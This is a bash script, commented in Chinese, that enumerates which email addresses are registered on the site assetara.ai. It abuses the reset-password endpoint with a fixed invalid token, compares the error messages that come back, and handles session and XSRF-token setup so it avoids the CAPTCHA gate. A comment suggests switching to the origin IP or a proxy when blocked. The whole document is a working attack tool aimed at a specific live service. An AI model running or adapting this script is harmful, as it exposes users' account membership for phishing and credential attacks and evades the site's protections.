#!/usr/bin/env bash
# assetara.ai /en/reset-password 邮箱注册枚举（无需验证码，仅信息泄露）
# 用法: ./enum.sh emails.txt
set -u
BASE="https://assetara.ai"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36'
LIST="${1:?usage: $0 emails.txt}"
J=$(mktemp)

# 0) 建立会话（不触发 Turnstile）
curl -sk -A "$UA" -c "$J" -b "$J" "$BASE/en/forgot-password" -o /dev/null

# 1) 取 XSRF-TOKEN 并 URL 解码
TOK=$(python3 - "$J" <<'PY'
import re,sys,urllib.parse
d=open(sys.argv[1]).read()
m=re.search(r'XSRF-TOKEN\s+(\S+)',d)
print(urllib.parse.unquote(m.group(1)) if m else "")
PY
)
[ -z "$TOK" ] && { echo "[-] 未取到 XSRF-TOKEN（被门禁拦了？换源站 IP 或代理）"; exit 1; }

RAND="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"   # 固定的无效 token，仅用于触发文案差异

while read -r email; do
  [ -z "$email" ] && continue
  curl -sk -A "$UA" -c "$J" -b "$J" \
    -H "X-XSRF-TOKEN: $TOK" -H 'X-Requested-With: XMLHttpRequest' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode "token=$RAND" \
    --data-urlencode "email=$email" \
    --data-urlencode 'password=<REDACTED>' \
    --data-urlencode 'password_confirmation=<REDACTED>' \
    -o /dev/null "$BASE/en/reset-password"

  page=$(curl -sk -A "$UA" -b "$J" "$BASE/en/forgot-password")
  if printf '%s' "$page" | grep -q "This password reset token is invalid"; then
    echo "EXISTS   $email"
  elif printf '%s' "$page" | grep -q "We can't find a user with that email address"; then
    echo "NOTFOUND $email"
  else
    echo "UNKNOWN  $email   # 419/门禁/文案变更，需人工看一眼"
  fi
  sleep 1
done < "$LIST"

rm -f "$J"
